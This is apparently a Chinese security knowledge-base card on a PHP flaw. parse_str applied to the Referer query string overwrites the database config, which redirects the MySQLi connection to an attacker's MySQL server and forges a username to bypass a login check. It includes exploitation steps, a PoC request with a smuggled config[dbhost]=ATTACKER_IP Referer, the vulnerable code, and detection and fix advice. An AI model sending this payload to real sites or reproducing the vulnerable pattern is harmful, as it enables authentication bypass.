---
id: web-generic-auth-parse-str-referer-config-overwrite-rogue-mysql-login-bypass
title: parse_str 解析 Referer 查询串覆盖 $config 数组：new MySQLi 连到攻击者 MySQL，用伪造的 username 查询结果绕过登录校验
type: scenario
domain: web
path: web/generic/auth
technique: parse-str-referer-config-overwrite-rogue-mysql
tags:
- php
- parse-str
- variable-override
- referer
- mysqli
- rogue-mysql
- auth-bypass
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-20T23:25:11+08:00'
  notes: 已对照原文与图1/图2核对：parse_url(Referer)+parse_str 覆盖 $config → new MySQLi 连攻击者 MySQL → 伪造 username 返回的示例链与原文一致；原文仅演示到配置覆盖与可控查询结果，登录校验绕过是原文对存在登录校验目标的推断（卡内边界已如实注明）；无受影响版本表述，未设 affected_versions。未在真实环境复测。
url: /docs/web/generic/auth/web-generic-auth-parse-str-referer-config-overwrite-rogue-mysql-login-bypass/
draft: false
kb_aliases:
- parse_str 变量覆盖 $config
- config[dbhost] 变量覆盖
- Referer 查询串变量覆盖
- parse_str 覆盖数据库配置
- 数据库连接指向攻击者 MySQL
- 变量覆盖绕过登录验证
- MySQLi 配置覆盖
- 攻击者 MySQL 伪造用户名
---

## 一句话结论

当页面用 `parse_str(parse_url($_SERVER['HTTP_REFERER'])['query'])` 把 Referer 的查询串按 `name=value` 注册成当前作用域变量时，攻击者传 `config[dbhost]=...&config[dbuser]=...&config[dbpass]=...&config[dbname]=...` 就能把全局数组 `$config` 整体覆盖，`new MySQLi($config['dbhost'], ...)` 于是连到攻击者自建的 MySQL 服务器，`SELECT username FROM users WHERE id=?` 返回什么 username 由攻击者决定——依赖该查询结果做登录校验的应用即被绕过。

## 原理

- **`parse_str` 的语义**：单参数 `parse_str($string)` 会把查询串解析成变量并设置到当前作用域，注册前不检查同名变量是否存在，所以会直接覆盖当前作用域中原有的变量；支持 `name[key]=value` 方括号数组语法。
- **示例代码链路（图 1）**：

```php
function getUser($id) {
    global $config, $db;
    if (!is_resource($db)) {
        $db = new MySQLi(
            $config['dbhost'],
            $config['dbuser'],
            $config['dbpass'],
            $config['dbname']
        );
    }
    $sql = "SELECT username FROM users WHERE id = ?";
    $stmt = $db->prepare($sql);
    $stmt->bind_param('i', $id);
    $stmt->bind_result($name);
    $stmt->execute();
    $stmt->fetch();
    return $name;
}

$var = parse_url($_SERVER['HTTP_REFERER']);
parse_str($var['query']);
$currentUser = getUser($id);
echo '<h1>'.htmlspecialchars($currentUser).'</h1>';
```

- **覆盖点**：`$config` 是全局数据库配置数组；`parse_str($var['query'])` 在脚本顶层执行，攻击者把 `config[dbhost]`、`config[dbuser]`、`config[dbpass]`、`config[dbname]` 放进 Referer 内容的 `?` 后面，`parse_str` 就把 `$config` 整体替换成攻击者给的关联数组（同时还可注入 `id` 等变量）。
- **劫持数据源**：`getUser()` 用被覆盖的 `$config` 调 `new MySQLi(...)`，连接落到攻击者服务器；`SELECT username FROM users WHERE id=?` 的结果行完全由攻击者 MySQL 伪造，`$name` 就变成任意字符串。若应用拿这个查询结果判断「用户存在/身份是谁」，就绕过了登录校验；在原示例里 `$currentUser` 被 `htmlspecialchars` 后输出。
- **为什么 Referer 也可控**：`$_SERVER['HTTP_REFERER']` 是请求头，攻击者用脚本/代理直接写该头即可；典型受害者场景是诱导用户从攻击者 URL（自带 `?config[...]&...` 查询串）点击/跳转，浏览器自动把带查询串的地址作为 Referer 带到目标页。
- **小实验（图 2）**：`$b = 3; parse_str('b=2'); print_r($b);` 输出 2——parse_str 不检查变量是否存在，直接覆盖已有变量。

## 触发条件

- PHP 代码在请求作用域里用 `parse_str()` 解析攻击者可控字符串（本例为 `parse_url($_SERVER['HTTP_REFERER'])['query']`），且未对键名/变量做白名单校验。
- 作用域内存在全局数组配置 `$config['dbhost'|'dbuser'|'dbpass'|'dbname']`，后续用其建 DB 连接（MySQLi/PDO）。
- 查询结果被用作登录/身份判断依据（用户名、权限等）。
- 攻击者能设置 Referer 头，目标能出站访问攻击者 MySQL 端口。

## 利用步骤

1. 在攻击机起一个可控 MySQL 服务端，准备 `users` 表和返回随意 username 的数据（例如让 `id=1` 返回 `admin`）。
2. 向目标页面发起请求，带 Referer 头：`Referer: http://attacker/?config[dbhost]=ATTACKER_IP&config[dbuser]=x&config[dbpass]=y&config[dbname]=db&id=1`（数组语法让 parse_str 生成 `$config` 数组）。
3. 目标 `parse_str` 覆盖 `$config` → `getUser($id)` 的 `new MySQLi(...)` 连接攻击者 MySQL → 返回伪造 username。
4. 应用的登录/身份校验拿到伪造结果：原文表述为「通过变量覆盖的方法，远程连接我们自己的 MySQL 服务器，从而绕过这块的登陆验证」。

## PoC

```http
GET /index.php HTTP/1.1
Host: target
Referer: http://attacker/?config[dbhost]=ATTACKER_IP&config[dbuser]=x&config[dbpass]=y&config[dbname]=db&id=1
```

被覆盖的配置与连接（原文图 1 关键行）：

```php
function getUser($id) {
    global $config, $db;
    if (!is_resource($db)) {
        $db = new MySQLi($config['dbhost'], $config['dbuser'], $config['dbpass'], $config['dbname']);
    }
    ...
    return $name;
}
$var = parse_url($_SERVER['HTTP_REFERER']);
parse_str($var['query']);
$currentUser = getUser($id);
```

变量覆盖验证（原文图 2）：

```php
<?php
$b = 3;
parse_str('b=2');
print_r($b);   // 2
```

## 变体与关联

- 同文另一条链（DedeCMS buy_action.php：parse_str + `$$k` 变量覆盖 `$cfg_dbprefix` → 表前缀 SQL 注入）：[[web-generic-sqli-dedecms56-buy-action-parse-str-cfg-dbprefix-sqli]]。
- 其它 parse_str 变量覆盖：[[web-php-var-overwrite-parse-str-querystring-key-check]]（单参数 parse_str 覆盖校验变量绕 sha1）、[[ctf-web-parse-str-varcov-md5-0e-loose-compare]]（数组覆盖 + md5 0e）、[[web-php-rce-webshell-extract-parse-str-overwrite-backtick-dshield]]。
- 覆盖 `$config`/配置数组的其它入口：[[web-generic-auth-php-variable-variable-config-array-bypass]]（`$$key` 把 $config 覆盖成数组绕 isAdmin）、[[web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass]]（覆盖 $GLOBALS）。
- 变量覆盖改数据库连接参数的其它案例：[[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]]（foreach `$$key` 覆盖 `$dbhost/$dbuser/...` 指向攻击者 MySQL → eval 写 webshell）。
- 攻击者 MySQL 服务端的其它利用（LOAD DATA LOCAL INFILE 反读文件）：[[web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf]]、[[web-generic-sqli-mysqli-user-controlled-connect-loadfile]]、[[web-generic-sqli-tinyshop-reinstall-dbhost-rogue-mysql-localfile-read]]。
- 变体：可控字符串换成其它来源（GET 参数、Cookie、日志等）；`$config` 也可只覆盖单个子键（如只换 `dbhost` 指向自己）；没有 `config[...]` 数组语法时可直接用平铺变量名覆盖 `$dbhost` 之类。
- 边界：原文示例只演示到「覆盖 `$config` → 连攻击者 MySQL → 返回可控 username」，`htmlspecialchars` 输出；「绕过登录验证」是原文对存在登录校验过程的目标的表述，原文未给出完整登录校验代码。

## 检测与防御

- 修复：不要在请求作用域里 `parse_str($str)` 注册变量，改用 `parse_str($str, $arr)` 写入独立数组并只按白名单取键；`extract()` 加 `EXTR_SKIP`；`$config` 等全局配置只从不可被请求覆盖的配置文件常量加载。
- 检测：Referer 的查询串出现 `config[`、`config%5b`、`dbhost`、`dbuser` 等键；`parse_str` 相关请求里出现不含于正常业务参数名的数组键；Web 进程外连非配置内数据库地址。
- 防御：数据库连接参数不得由请求期变量决定；出站访问控制只允许业务库；禁止请求头进入变量注册路径。
